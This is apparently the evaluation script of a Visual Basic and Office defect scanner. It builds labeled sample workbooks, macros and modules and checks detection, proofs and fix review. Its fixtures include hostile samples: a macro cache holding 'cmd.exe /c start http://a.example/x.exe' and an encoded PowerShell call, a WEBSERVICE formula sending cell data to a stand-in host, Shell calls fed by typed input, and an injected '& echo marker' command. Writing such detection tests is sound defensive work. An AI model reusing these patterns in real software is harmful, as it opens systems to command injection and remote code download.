#!/usr/bin/env python3
"""Test the skill's own tools: detection on labeled samples, workbooks and Office files, proofs in four engines, fixes and the hand over.

  python3 evals/run_evals.py          needs git. Proofs of Visual Basic .NET need the .NET SDK, 6 or later; proofs of VBA need LibreOffice;
                                      proofs of VBScript need Windows, or Wine on Linux. What is missing here is said and not counted as passed

Everything runs in temporary folders on this machine. GitHub is replaced by a stand-in.
"""
import collections
import contextlib
import datetime as dt
import http.server
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tempfile
import threading

HERE = os.path.dirname(os.path.abspath(__file__))
SCRIPTS, SAMPLES = os.path.join(HERE, "..", "scripts"), os.path.join(HERE, "samples")
WORKFLOW = os.path.join(HERE, "..", "..", "..", "Workflow_and_Traceability")
CATALOG = os.path.join(HERE, "..", "..", "..", "catalog.json")
sys.path[:0] = [SCRIPTS, HERE]
import engines      # noqa: E402
import make_office  # noqa: E402
import office       # noqa: E402
import proof_cases  # noqa: E402
import prove        # noqa: E402
import rules        # noqa: E402
import scan         # noqa: E402
import sdk          # noqa: E402
import vbflow       # noqa: E402
import vbmodel      # noqa: E402

os.environ.update(ACTOR_BY="Test bot", ACTOR_MODEL="Model A 1", ACTOR_SESSION="s1", ACTOR_WHY="It is a test of the skill")      # an AI says who it is and why
os.environ["SCAN_DEBUG"] = "1"                  # a check that fails is an error here, not a note
checks = []


def expect(name, ok, detail=""):
    checks.append(bool(ok))
    print(f"{'pass' if ok else 'FAIL'}  {name}{'' if ok else '  <- ' + str(detail)[-900:]}", flush=True)


def run(*cmd, env=None, cwd=None):
    p = subprocess.run([sys.executable if c == "PY" else c for c in cmd], capture_output=True, text=True, env=dict(os.environ, **(env or {})), cwd=cwd)
    return p.returncode, p.stdout + p.stderr


def tool(name, *args, **kw):
    return run("PY", os.path.join(SCRIPTS, name + ".py"), *args, **kw)


def write(root, files):
    for name, body in files.items():
        path = os.path.join(root, name)
        os.makedirs(os.path.dirname(path), exist_ok=True)
        with open(path, "wb" if isinstance(body, bytes) else "w") as fh:
            fh.write(body)


def found(root, **kw):
    return {(f["file"], f["line"], f["rule"]) for f in scan.scan(root, **kw)["findings"]}


# ---------------------------------------------------------------- reading and detection
ID = r"VB-[A-Z]{3}-\d\d"
SOURCES = (".bas", ".cls", ".frm", ".vb", ".vbs", ".asp", ".hta")


def labels(path):
    out = set()
    with open(path, encoding="utf-8") as fh:
        for n, line in enumerate(fh, 1):
            m = re.search(r"EXPECT(-NEXT)? (VB-.*)", line)
            if m:
                out |= {(n + bool(m[1]), r) for r in re.findall(ID, m[2])}
    return out


def project(d, name):
    """A copy of a sample project under the real file names. In the catalog, build files end with .sample, so that no service reads them as ours."""
    here = shutil.copytree(os.path.join(SAMPLES, name), os.path.join(d, name))
    for b, _, fs in os.walk(here):
        for n in fs:
            if n.endswith(".sample"):
                os.rename(os.path.join(b, n), os.path.join(b, n[:-7]))
    return here


def notes(d, name, data):
    """{rule: notes and code} of one file made for the test."""
    write(d, {name: data})
    out = collections.defaultdict(list)
    for f in scan.scan(os.path.join(d, os.path.dirname(name)))["findings"]:
        out[f["rule"][3:]].append(f"{f['note']} | {f['code']}")
    return out


def books(d):
    """Workbooks, Office files and programs with one mistake each, made here. Returns the checks that were seen."""
    seen = set()

    def look(rule, data, *words, name="b.xlsx"):
        got = notes(d, f"{rule}/{name}", data)
        ok = any(all(w in x for w in words) for x in got.get(rule, ()))
        if ok:
            seen.add("VB-" + rule)
        else:
            expect(f"{rule} is found in a file made for it", False, dict(got))
    sheet = lambda cells, how=None, **kw: make_office.book({"Data": (cells, how or {})}, **kw)
    column = lambda f, n=6: {f"B{r}": f.replace("#", str(r)) for r in range(1, n + 1)}
    look("XLS-01", sheet({"A1": 5, "B1": "#REF!"}), "#REF!")
    look("XLS-02", sheet({**column("=A#*2"), "B3": "=A3*3"}), "its neighbor")
    look("XLS-03", sheet({**column("=A#*2"), "B3": 7}), "beside it calculate")
    look("XLS-04", sheet({"A1": 5, "B1": "=A1*0.7457"}), "0.7457")
    look("XLS-05", sheet({"A1": "=[1]Data!A1"}, links=["file:///C:/old/x.xlsx"]), "x.xlsx")
    look("XLS-06", make_office.book({"Data": ({"A1": "=Limits!A1"}, {}), "Limits": ({"A1": 9}, {"state": "hidden"})}), "hidden")
    look("XLS-07", make_office.book({"Setpoints": ({"A1": 5, "B1": "=A1*2"}, {})}), "formulas")
    look("XLS-08", sheet({"A1": 5, **column("=$A$1*2")}), "input")
    look("XLS-09", sheet({"A1": 5}, calc='calcMode="manual"'), "by hand")
    look("XLS-10", sheet({"A1": 5}, calc='fullPrecision="0"'), "fullPrecision")
    look("XLS-11", sheet({"A1": 5, "B1": "=VLOOKUP(A1,C1:D9,2)"}), "VLOOKUP")
    look("XLS-12", sheet({"A1": 5, "A2": "7", "A3": 9, "A4": "=SUM(A1:A3)"}), "7")
    look("XLS-13", sheet({"A1": "Inlet [bar]", "B1": "Outlet [psi]", "A2": 5, "B2": 6, "C2": "=A2-B2"}), "bar and psi")
    look("XLS-14", sheet({"A1": '=WEBSERVICE("http://x.example/?v="&B1)'}), "WEBSERVICE")
    look("XLS-15", sheet({"A1": 5}, connections='<connection id="1" name="hist" type="5"><dbPr connection="Provider=SQLOLEDB;User ID=sa;Password=plant4711" command="x"/></connection>'), "password")
    look("XLS-16", sheet({"A1": 5}, names={"limit": ("#REF!", 0)}), "points to nothing")
    look("XLS-17", sheet({"A1": 1, "A2": 2, "A3": 3, "A4": 4, "A6": "=SUM(A1:A3)", "A5": 5}), "is left out")
    look("XLS-18", sheet({"A1": 5, "B1": "=IFERROR(A1/C1,0)"}), "IFERROR")
    look("XLS-19", sheet({"A1": 5}, date1904=True), "1904")
    look("XLS-20", sheet({"A1": 5, **column("=A1*2", 24)}), "formulas")
    look("XLS-21", sheet({"A1": 5, "B1": "=A1+NOW()"}), "NOW")
    look("SAF-12", make_office.book({"Trip point": ({"A1": 5, "B1": "=A1*2"}, {})}), "no lock")
    code = "Public Sub Go()\n    Worksheets(\"Data\").Range(\"A1\").Value = 1\nEnd Sub\n"
    macros = lambda src=code, cache=b"", **kw: sheet({"A1": 5}, macros=make_office.vba_project({"ThisWorkbook": ("", "Document", b""), "Module1": (src, "Module", cache)}, **kw))
    look("OFF-02", macros("", b"\1\2cmd.exe /c start http://a.example/x.exe\0\1powershell -enc AAAA\0"), "the source does not have", name="b.xlsm")
    look("OFF-03", macros(listed=["ThisWorkbook"]), "Module1", name="b.xlsm")
    look("OFF-04", make_office.book({"Data": ({"A1": 5}, {}), "Macro1": ({"A1": "=HALT()"}, {"kind": "macro"})}), "Macro1", name="b.xlsm")
    look("OFF-05", macros(password=True), "readable", name="b.xlsm")
    look("OFF-06", macros(), "no signature", name="b.xlsm")
    link = '<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="https://files.example/t.dotm" TargetMode="External"/></Relationships>'
    look("OFF-08", sheet({"A1": 5}, more={"word/_rels/settings.xml.rels": link}), "t.dotm")
    look("OFF-09", sheet({"A1": 5}, more={"xl/embeddings/oleObject1.bin": b"\0" * 64}), "oleObject1.bin")
    look("OFF-21", macros(refs=["*\\G{0}#1.0#0#C:\\Users\\eva\\tools.dll#Tools"]), "private path", name="b.xlsm")
    look("BIN-01", make_office.program(), "MSVBVM60", name="pump.exe")
    look("BIN-02", make_office.program(), "no ASLR", name="pump.exe")
    look("BIN-03", make_office.program(), "password", name="pump.exe")
    look("BIN-04", make_office.program(), "MSVBVM60", name="pump.exe")
    write(d, {"BLD-07/pump.pdb": b"symbols"})
    look("BLD-07", make_office.program(), "symbols", name="pump.exe")
    shown = json.dumps(notes(d, "BIN-03/pump.exe", make_office.program())) + json.dumps(notes(d, "XLS-15/b.xlsx", sheet({"A1": 5}, connections='<connection id="1" name="hist" type="5"><dbPr connection="Password=plant4711" command="x"/></connection>')))
    expect("a password inside of a program or workbook is found and not shown", "plant4711" not in shown, shown)
    quiet = make_office.book({"Pressure": ({"A1": "Inlet [bar]", "B1": "Drop [bar]", "C1": "Version 3, 2026-12-01, changes: see sheet 2, checked by E. Berg", "A2": 5, "B2": "=A2*2", "A3": 6, "B3": "=A3*2", "A4": 7, "B4": "=A4*2"}, {"validation": "A2:A4", "protected": True})})
    expect("a workbook made with care is not reported", not notes(d, "quiet/b.xlsx", quiet), dict(notes(d, "quiet/b.xlsx", quiet)))
    return seen


def detection(d):
    want_all, hit_all, extra_all, covered = 0, 0, 0, set()
    for name in sorted(n for n in os.listdir(SAMPLES) if n.endswith(SOURCES)):
        path = os.path.join(SAMPLES, name)
        want, got = labels(path), {(n, r) for _, n, r in found(path)}
        want_all, hit_all, extra_all = want_all + len(want), hit_all + len(want & got), extra_all + len(got - want)
        covered |= {r for _, r in want}
        expect(f"{name}: " + ("every planted defect found, nothing else reported" if want else "correct code, nothing reported"), want == got, f"missed {sorted(want - got)} extra {sorted(got - want)}")
    here = project(d, "old_project")
    want = {(f, n, r) for f, n, r in OLD}
    got = found(here)
    want_all, hit_all, extra_all = want_all + len(want), hit_all + len(want & got), extra_all + len(got - want)
    covered |= {r for _, _, r in want}
    expect("an old project, its setup, its pages and its log are found", want == got, f"missed {sorted(want - got)} extra {sorted(got - want)}")
    print(f"      labeled defects {want_all}, found {hit_all}, missed {want_all - hit_all}, false alarms {extra_all}; precision {hit_all / max(1, hit_all + extra_all):.0%}, recall {hit_all / want_all:.0%}")
    seen = books(os.path.join(d, "books"))
    expect("workbooks, Office files and compiled programs with one mistake each are found", len(seen) >= 35, sorted(seen))
    covered |= seen | {"VB-QLT-02", "VB-ANA-01"}                # these are tested below
    missing = set(rules.RULES) - covered
    expect("every check has at least one test", not missing, missing)
    with open(os.path.join(HERE, "..", "references", "checks.md"), encoding="utf-8") as fh:
        expect("the reference page matches the rules in the code", fh.read() == rules.page())
    with open(os.path.join(HERE, "..", "references", "coding-standards.md"), encoding="utf-8") as fh:
        expect("the coding standards page matches the rules in the code", fh.read() == rules.standards())
    bad = "Public Sub F()\n    Shell InputBox(\"CMD\") & \" x\", vbHide\nEnd Sub\n"
    write(d, {"a/A.bas": bad})
    mine = lambda: {f["fingerprint"] for f in scan.scan(os.path.join(d, "a"))["findings"] if f["rule"].startswith("VB-CMD")}
    one = mine()
    write(d, {"a/A.bas": "' moved\n\n\n" + bad})
    expect("a finding keeps its ID when lines move", one and one == mine(), one)
    fp = next(iter(one), "")
    entry = {"fingerprint": fp, "decision": "accepted_risk", "reason": "r", "approved_by": "p", "approved_on": "2026-01-01", "expires": "2026-02-01"}
    states = [next((f for f in scan.scan(os.path.join(d, "a"), {fp: entry}, dt.date(2026, m, 15))["findings"] if f["fingerprint"] == fp), {}).get("status") for m in (1, 3)]
    expect("an accepted risk opens again when its date passes", states == ["accepted_risk", "open"], states)
    write(d, {"b/B.bas": "Option Explicit\n" + "".join(f"Public Function F{i}() As Long\n    F{i} = {i}\nEnd Function\n\n" for i in range(800))})
    expect("a very long module is reported", any(r == "VB-QLT-02" for _, _, r in found(os.path.join(d, "b"))), found(os.path.join(d, "b")))
    write(d, {"i/I.bas": "Option Explicit\n#If VBA7 Then\nPublic Sub A()\n    Beep\nEnd Sub\n#Else\nPublic Sub B()\n    Shell InputBox(\"CMD\") & \" x\", vbHide\nEnd Sub\n#End If\n"})
    expect("the branch of #If for the other version is read as well", any(r.startswith("VB-CMD") for _, _, r in found(os.path.join(d, "i"))), found(os.path.join(d, "i")))


OLD = {
    ("Main.bas", 4, "VB-EVT-11"),
    ("Pump.vbp", 1, "VB-OLD-01"),
    ("Pump.vbp", 3, "VB-BLD-02"),
    ("Pump.vbp", 4, "VB-OLD-02"),
    ("Pump.vbp", 7, "VB-BLD-03"),
    ("Pump.vbp", 9, "VB-BLD-05"),
    ("Pump.vbp", 10, "VB-BLD-06"),
    ("Pump.vbp", 15, "VB-BLD-01"),
    ("Pump.vbp", 16, "VB-BLD-01"),
    ("net/Line.vbproj", 1, "VB-DOT-01"),
    ("net/Line.vbproj", 5, "VB-DOT-02"),
    ("setup/install.bat", 1, "VB-BLD-04"),
    ("setup/install.log", 2, "VB-BLD-03"),
    ("web/Default.aspx", 1, "VB-DOT-16"),
    ("web/Default.old", 1, "VB-WEB-08"),
    ("web/config.inc", 1, "VB-OLD-08"),
    ("web/config.inc", 1, "VB-WEB-08"),
}


def reading(d):
    many = {"vb6": """VERSION 5.00
Begin VB.Form Panel
   Begin VB.Timer Timer1
      Interval        =   500
   End
End
Attribute VB_Name = "Panel"
DefInt A-H
Option Base 1
Private Type Frame_: Head As String * 4: Data(1 To 8) As Byte: End Type
Private WithEvents Link_ As Winsock
Public Property Get Level!(): Level! = 1.5: End Property
Private Sub Timer1_Timer()
10  On Local Error GoTo Bad
    Static n%, s$: n% = n% + 1: s$ = "a" & Chr$(&H41&) & Mid$("abc", 2)
    If n% > 3 Then GoSub Part Else If n% = 2 Then Debug.Print "x"; n%, Else Print #1, Tab(5); "y"
    Select Case n%: Case 1 To 3, Is > 9: Beep: Case Else: End Select
    With Me: .Caption = "a": !Text1 = "b": End With
    Do While Not EOF(1): Line Input #1, s$: Loop
    For Each x In Array(1, 2): Next x
    Exit Sub
Part: Return
Bad: Resume Next
End Sub
""", "vbs": """<job>""", "vbnet": """Option Strict On
Imports <xmlns:a="http://x.example">
Namespace Plant
    <Serializable> Public NotInheritable Class Station(Of T As {Class, New})
        Implements IDisposable
        Public Property Name As String = $"P{1 + 1:D2} {If(True, "a", "b")}"
        Private ReadOnly all As New Dictionary(Of String, List(Of Integer?)) From {{"a", New List(Of Integer?) From {1, Nothing}}}
        Public Custom Event Changed As EventHandler
            AddHandler(value As EventHandler)
            End AddHandler
            RemoveHandler(value As EventHandler)
            End RemoveHandler
            RaiseEvent(sender As Object, e As EventArgs)
            End RaiseEvent
        End Event
        Public Async Function Go(Optional t As CancellationToken = Nothing) As Task(Of Integer) Implements IGo.Go
            Dim q = From x In all.Keys Where x.Length > 1 Order By x Descending
                    Select New With {.Key = x, .Twice = x.Length * 2}
            Dim f = Async Function(a As Integer)
                        Await Task.Delay(a)
                        Return a << 2
                    End Function
            Dim page = <root id=<%= q.Count() %>><b>text</b></root>
            Try
                Return Await f(1)
            Catch ex As IOException When ex.HResult <> 0
                Throw
            Finally
                RemoveHandler Changed, AddressOf Me.Later
            End Try
        End Function
        Public Shared Narrowing Operator CType(x As Station(Of T)) As Integer
            Return DirectCast(CObj(1), Integer)
        End Operator
        Public Sub Dispose() Implements IDisposable.Dispose
        End Sub
    End Class
End Namespace
"""}
    many["vbs"] = "Option Explicit\nClass A\n  Private m_x\n  Public Default Property Get X : X = m_x : End Property\n  Public Property Set Y(ByRef v) : Set m_x = v : End Property\nEnd Class\nDim a, b() : ReDim Preserve b(5)\nOn Error Resume Next\nSet a = New A\nWith a : .Y = Nothing : End With\nExecuteGlobal \"x = 1\" : If Err Then WScript.Quit 1\nDo : Loop While False\n"
    for dialect, text in many.items():
        u = vbmodel.parse("x." + {"vb6": "frm", "vbs": "vbs", "vbnet": "vb"}[dialect], text, dialect)
        expect({"vb6": "Visual Basic 6 is read: forms, types, line numbers, GoSub, type signs", "vbs": "VBScript is read: classes, properties, statements outside of procedures", "vbnet": "Visual Basic .NET is read: generics, events, queries, lambdas, XML, async"}[dialect], not u.problems and u.procs, u.problems)
    page = {"in/Msg.bas": "Option Explicit\nPublic Name_ As String\nPublic Sub Take()\n    Name_ = InputBox(\"File\")\n    Remove_ Name_\nEnd Sub\n", "in/Store.bas": "Option Explicit\nPublic Sub Remove_(ByVal n As String)\n    Kill \"C:\\Data\\\" & n\nEnd Sub\n"}
    write(d, page)
    expect("typed text is followed into another module", ("in/Store.bas", 3, "VB-FIL-02") in found(d) or ("in/Store.bas", 3, "VB-FIL-01") in found(d), found(d))
    write(d, {"c/C.bas": b"\0\0\0\1binary", "old/D.bas": "' Gr\u00f6\u00dfe\nOption Explicit\n".encode("cp1252"), "x/P.cs": "class P { }\n", "x/run.ps1": "Get-Date\n"})
    r = scan.scan(d)
    odd = {x["file"]: x["reason"] for x in r["not_scanned"]}
    expect("other languages in the same folder are sent on to their own skill", "defect-testing:dotnet" in odd.get("x/P.cs", "") and "defect-testing:shell" in odd.get("x/run.ps1", ""), odd)
    expect("binary content is reported as not read, and old character sets are read", "c/C.bas" in odd and "old/D.bas" not in odd, odd)
    write(d, {"tests/T.bas": "Option Explicit\nPublic Sub F()\n    Shell InputBox(\"CMD\") & \" x\", vbHide\nEnd Sub\n"})
    expect("test code is left out and said so, unless it is asked for", not any("T.bas" in f for f, _, _ in found(d)) and "tests/T.bas" in scan.scan(d)["tests_left_out"] and any("T.bas" in f for f, _, _ in found(d, tests=True)))
    old = make_office.vba_project({"ThisWorkbook": ("Private Sub Workbook_Open()\n    Beep\nEnd Sub\n", "Document", b""), "Module1": ("Option Explicit\n" + "Public Sub Go()\n    Beep\nEnd Sub\n" * 90, "Module", b"")})
    book = office.open_book(make_office.book({"A": ({"A1": 5}, {})}, macros=old))
    expect("the macros are read out of an Office file without Office, packed text included", not book.problems and [len(m["source"].split("Beep")) for m in book.vba[0].modules] == [2, 91], book.problems)
    write(d, {"an/A.vb": "Public Class A\n    Public Function F(d As Double) As Integer\n        Dim i As Integer = d\n        If i = 5 Then Return 1\n    End Function\nEnd Class\n"})
    if sdk.compilers():
        got = {(f["rule"], f["line"]) for f in scan.scan(os.path.join(d, "an"), analyze=True)["findings"]}
        expect("warnings of the Visual Basic compiler are added", ("VB-ANA-01", 3) in got, got)
    write(d, {"an/ext.sarif": json.dumps({"version": "2.1.0", "runs": [{"tool": {"driver": {"name": "Other analyzer", "rules": [{"id": "X1", "properties": {"tags": ["external/cwe/cwe-476"]}}]}}, "results": [
        {"ruleId": "X1", "message": {"text": "may be null"}, "locations": [{"physicalLocation": {"artifactLocation": {"uri": "A.vb"}, "region": {"startLine": 4}}}]},
        {"ruleId": "X1", "message": {"text": "elsewhere"}, "locations": [{"physicalLocation": {"artifactLocation": {"uri": "/opt/other/B.vb"}, "region": {"startLine": 3}}}]}]}]})})
    out = os.path.join(d, "an.json")
    tool("scan", os.path.join(d, "an"), "--sarif", os.path.join(d, "an/ext.sarif"), "--out", out)
    with open(out) as fh:
        rows = {(f["line"], f["cwe"]) for f in json.load(fh)["findings"] if f["rule"] == "VB-ANA-01"}
    expect("results of another analyzer are read, and only for this project", rows == {(4, "CWE-476")}, rows)


def surface_check(d):
    code, out = tool("surface", "--self-check")
    expect("every word of the reader is on the surface page", " 0 not classified" in out.split("\n")[0], out)
    if sdk.compilers():
        expect("every name of the runtime library of Visual Basic .NET is on the page", code == 0 and "runtime library of Visual Basic .NET" in out, out)
    import surface
    keep = surface.PAGE
    with open(keep, encoding="utf-8") as fh:
        body = fh.read()
    surface.PAGE = os.path.join(d, "p.md")
    with open(surface.PAGE, "w", encoding="utf-8") as fh:
        fh.write(body.replace("`StrReverse`", "").replace("`DateDiff`", ""))
    with contextlib.redirect_stdout(io.StringIO()) as text, contextlib.redirect_stderr(io.StringIO()):
        code = surface.self_check()
    surface.PAGE = keep
    expect("a name missing from the surface is noticed", code == 1 and "datediff" in text.getvalue().lower(), text.getvalue()[-300:])
    code, out = tool("surface", SAMPLES)
    expect("the surface of a project is listed, with HMI parts, controls and Windows calls", code == 0 and all(x in out for x in ("SmartTags", "OPCGroup", "GetTickCount", "Recordset", "Winsock")), out)


# ---------------------------------------------------------------- the target used for proofs and fixes
APP = {
    "src/Pump.bas": '''Attribute VB_Name = "Pump"
Option Explicit

Public Sub Ping(ByVal cell As Range)
    Shell Environ$("SystemRoot") & "\\System32\\ping.exe " & cell.Value, vbMinimizedNoFocus
End Sub

Public Function Speed() As Long
    Speed = CLng(InputBox("Speed"))
End Function

Public Function Total(ByVal a As Long, ByVal b As Long) As Long
    Total = a + b
End Function
''',
    "check.py": '''import re, sys
text = open("src/Pump.bas").read()
sys.exit(0 if re.search(r"Total = a \\+ b", text) and "Function Speed" in text else 1)
'''}
COMMAND_PROOF = '''Option Explicit

Private Function Said(ByVal text As String) As String
    Dim c As New Stand_Range
    c.Value = text
    On Error Resume Next
    Ping c
    Said = ProofSaid("Shell")
End Function

Public Function NormalUse() As Boolean
    NormalUse = InStr(Said("plc1"), "ping.exe plc1") > 0
End Function

Public Function Control() As Boolean
    Control = InStr(Said("plc-2.local"), "&") > 0
End Function

Public Function Attack() As Boolean
    Attack = InStr(Said("plc1 & echo marker"), "& echo marker") > 0
End Function
'''
SPEED_PROOF = '''Option Explicit

Private Function Typed(ByVal text As String) As Long
    ProofAnswer = text
    Typed = Speed()
End Function

Public Function NormalUse() As Boolean
    NormalUse = Typed("50") = 50
End Function

Public Function Control() As Boolean
    Control = Typed("60") <> 60
End Function

Public Function Attack() As Boolean
    Attack = Typed("fast") = 1
End Function
'''
SOURCE = "src/Pump.bas"
GOOD = APP[SOURCE].replace('    Shell Environ$("SystemRoot") & "\\System32\\ping.exe " & cell.Value', '''    Dim device As String
    device = CStr(cell.Value)
    If Len(device) = 0 Or Len(device) > 60 Or Left$(device, 1) = "-" Or device Like "*[!A-Za-z0-9.-]*" Then
        Err.Raise vbObjectError + 513, "Ping", "This is no name of a device"
    End If
    Shell Environ$("SystemRoot") & "\\System32\\ping.exe " & device''')
SAFE_SPEED = ('    Speed = CLng(InputBox("Speed"))\n', '''    Dim text As String
    text = InputBox("Speed")
    If Len(text) = 0 Or Len(text) > 5 Or text Like "*[!0-9]*" Then
        MsgBox "Please type a number from 0 to 99999."
        Exit Function
    End If
    Speed = CLng(text)
''')
FIX = {"why_it_matters": "Anybody who can write a cell can start programs on this computer.", "exact_fix": "Accept only letters, digits, points and hyphens in the name of a device.",
       "behavior_change": "Names with other signs now give an error instead of a ping.", "undo": "Revert this one commit.", "proof": "CommandProof.bas", "build": {"stubs": ["Stand_Range.cls"]}}


class Repo:
    def __init__(self, d):
        self.root, self.kit, self.n = os.path.join(d, "repo"), os.path.join(d, "kit"), 0
        write(self.root, dict(APP, **{".gitignore": "out/\n"}))
        write(self.kit, {"CommandProof.bas": COMMAND_PROOF, "SpeedProof.bas": SPEED_PROOF, "Stand_Range.cls": "Public Value As Variant\n"})
        self.test = f'"{sys.executable}" check.py'
        self.git("init", "-q", "-b", "main")
        self.commit("start")
        rows = scan.scan(self.root)["findings"]
        self.command = next(f for f in rows if f["rule"] in ("VB-CMD-01", "VB-CMD-02"))["fingerprint"]
        self.speed = next(f for f in rows if f["rule"] == "VB-NUM-09")["fingerprint"]

    def git(self, *args):
        subprocess.run(["git", "-C", self.root, "-c", "user.name=t", "-c", "user.email=t@localhost", *args], check=True, capture_output=True)

    def commit(self, text):
        self.git("add", "-A")
        self.git("commit", "-q", "-m", text)

    def check(self, files, fingerprint=None, fix=None):
        self.n += 1
        self.git("checkout", "-q", "-B", f"try{self.n}", "main")
        write(self.root, files)
        self.commit("fix")
        write(self.kit, {"fix.json": json.dumps({**FIX, "regression_command": self.test, **(fix or {})})})
        out = os.path.join(self.kit, f"out{self.n}")
        code, text = tool("fix_pr", "check", "--repo", self.root, "--base", "main", "--head", f"try{self.n}", "--fingerprint", fingerprint or self.command, "--fix", os.path.join(self.kit, "fix.json"), "--out", out)
        self.git("checkout", "-q", "main")
        return code, re.findall(r"^BLOCK ([^:]+):", text, re.M), text, out


def proofs(d):
    root, kit = os.path.join(d, "code"), os.path.join(d, "kit")
    write(root, proof_cases.files())
    write(kit, proof_cases.STUBS)
    have = [n for n, _ in prove.versions()] if sdk.compilers() else []
    here = {"net": bool(have), "vba": bool(engines.version("office")), "vbs": bool(engines.version("script")), "asp": bool(engines.version("script"))}
    for kind, what in (("net", "the .NET SDK"), ("vba", "LibreOffice"), ("vbs", "a script host")):
        if not here[kind]:
            expect(f"{what} is here for the proofs", False, "install it, or run the skill where it is")
    for name, (file, rule, mark, normal, control, attack, more, spec, want, text) in proof_cases.CASES.items():
        kind = name.split(":")[0]
        if not here[kind] or name in proof_cases.LINUX and os.name == "nt" or "leaves this machine" in name and not prove.fence() and have and have[0] == "framework":
            continue
        f = place(root, file, rule, mark)
        written, body = proof_cases.proof(name)
        write(kit, {written: body})
        for v in (have if name in proof_cases.EVERYWHERE else have[:1]) if kind == "net" else [None]:
            if v == "2.1":                              # the runtime library of this version has no On Error and no End, so the sample does not compile there
                continue
            got = prove.run_proof(os.path.join(kit, written), f, root, v, spec=spec)
            if want == "inconclusive" and "engine of Microsoft" in text and os.name == "nt" and kind != "vba":
                continue
            expect(f"{want.replace('_', ' ')}" + (f" with {v}" if v else "") + f": {name}", got["result"] == want and text in json.dumps(got), got)
    if have:
        write(root, {"net/Plant.vbproj": proof_cases.PROJECT.format(unchecked="true")})
        prove.index.cache_clear()
        body = proof_cases.NET.replace("{extra}", "").replace("{normal}", "Return s.Seconds(2) = 7200").replace("{control}", "Return s.Seconds(5) < 0").replace("{attack}", "Return s.Seconds(1000000) < 0")
        write(kit, {"Proof.vb": body})
        got = prove.run_proof(os.path.join(kit, "Proof.vb"), place(root, "Station.vb", "DOT-02", "hours * 3600"), root)
        expect("confirmed: the project switched the overflow check off, and the proof is compiled the same way", got["result"] == "confirmed", got)
    if here["vba"]:
        part = lambda text: text.split('"\n', 1)[1]
        macros = make_office.vba_project({"ThisWorkbook": ("", "Document", b""), "Pump": (part(proof_cases.PUMP), "Module", b""), "Tank": (part(proof_cases.TANK), "Class", b""), "Shared_": (part(proof_cases.SHARED), "Module", b"")})
        shop = os.path.join(d, "shop")
        write(shop, {"Plant.xlsm": make_office.book({"A": ({"A1": 5}, {})}, macros=macros)})
        written, body = proof_cases.proof("vba: a valve that stays open after an error")
        write(kit, {written: body})
        got = prove.run_proof(os.path.join(kit, written), place(shop, "Plant.xlsm!/Pump.bas", "SAF-02", "comm.Run seconds_"), shop)
        expect("confirmed: a macro inside of a workbook, with its class and its shared module", got["result"] == "confirmed", got)
        record(d)


def place(root, file, rule, mark):
    """The finding that a proof belongs to."""
    u = next(u for u in engines.units(root) if u.path == file or u.path.endswith("/" + file))
    text = u.source if mark in u.source else "\n".join(u.lines)
    line = text[:text.index(mark)].count("\n") + 1
    p = next((p for p in u.procs if p.line <= line <= p.end), None)
    return {"rule": "VB-" + rule, "file": u.path, "line": line, "end_line": line, "scope_lines": [p.line, p.end] if p else None}


def record(d):
    r = Repo(d)
    rec, out = os.path.join(r.kit, "record.json"), os.path.join(r.kit, "o")
    tool("prove", "init", "--target", r.root, "--record", rec)
    with open(rec) as fh:
        data = json.load(fh)
    code, text = tool("prove", "run", "--target", r.root, "--record", rec, "--out", out)
    expect("an empty record is refused", code == 1 and "inconclusive" in text, text)
    for e in data["findings"]:
        e.update(input_source="a cell that everybody can write", impact="a program starts on this computer")
        e.update({"proof": "CommandProof.bas", "build": {"stubs": ["Stand_Range.cls"]}} if e["fingerprint"] == r.command else {"proof": "SpeedProof.bas"} if e["fingerprint"] == r.speed else {"no_proof_reason": "needs_windows"})
    write(r.kit, {"record.json": json.dumps(data)})
    code, text = tool("prove", "run", "--target", r.root, "--record", rec, "--out", out)
    expect("a command from a cell and typed text without a check are confirmed", text.count("confirmed ") == 2, text)
    kit = os.path.join(d, "export")
    code, text = tool("prove", "export", "--target", r.root, "--record", rec, "--out", kit)
    here = os.path.join(kit, r.command)
    names = set(os.listdir(here)) if os.path.isdir(here) else set()
    expect("the same proof is written as modules for Office and Visual Basic 6", {"ProofGo.bas", "ProofOffice.bas", "ProofSteps.bas", "Pump.bas", "Stand_Range.cls"} <= names, (names, text))
    log = "PROOF: started\r\nPROOF-RAN 5\r\nPROOF: returned {}\r\n"
    write(here, {"proof-NormalUse.txt": log.format("true"), "proof-Control.txt": log.format("false"), "proof-Attack.txt": log.format("true")})
    code, text = tool("prove", "read", "--target", r.root, "--record", rec, "--out", kit)
    with open(os.path.join(kit, "results.json")) as fh:
        got = {x["finding"]["fingerprint"]: x for x in json.load(fh)["results"]}.get(r.command, {})
    expect("the logs that come back from there become a result", got.get("result") == "confirmed" and "Office or Visual Basic 6" in json.dumps(got), (got, text))


class GitHub(http.server.BaseHTTPRequestHandler):
    private, posts, pulls = False, [], []

    def reply(self, data):
        raw = json.dumps(data).encode()
        self.send_response(200)
        self.send_header("Content-Length", str(len(raw)))
        self.end_headers()
        self.wfile.write(raw)

    def do_GET(self):
        self.reply(self.pulls if "/pulls" in self.path else {"private": self.private, "visibility": "private" if self.private else "public"})

    def do_POST(self):
        body = json.loads(self.rfile.read(int(self.headers["Content-Length"])))
        self.posts.append((self.path, body))
        self.reply({"number": 1, "html_url": "https://example.invalid/pull/1"})

    def log_message(self, *a):
        pass


def fixes(d):
    if not engines.version("office"):
        expect("LibreOffice is here to test the fixes", False, "install it, or run the skill where it is")
        return
    r = Repo(d)
    code, blocked, text, ready = r.check({SOURCE: GOOD})
    expect("a good fix is ready for a person", code == 0 and not blocked, text)
    with open(os.path.join(ready, "pull-request.md")) as fh:
        page = fh.read()
    expect("the review page asks for a decision and shows who did what", "Your decision is needed" in page and "AI final review" in page and "Model A 1" in page, page)

    def bad(name, gates, files, **kw):
        code, blocked, text, _ = r.check(files, **kw)
        expect(f"blocked: {name}", code == 1 and set(gates) <= set(blocked), text)
    bad("fix that only hides the defect", ["Defect stopped after"], {SOURCE: GOOD.replace("A-Za-z0-9.-", "A-Za-z0-9.& -")})
    bad("fix that breaks normal use", ["Defect stopped after"], {SOURCE: GOOD.replace("[!A-Za-z0-9.-]", "[!0-9]")})
    bad("fix that breaks another procedure", ["Existing tests"], {SOURCE: GOOD.replace("Total = a + b", "Total = a - b")})
    bad("fix that also edits another file", ["Only this fix"], {SOURCE: GOOD, "src/More.bas": "Option Explicit\nPublic Const A As Long = 1\n"})
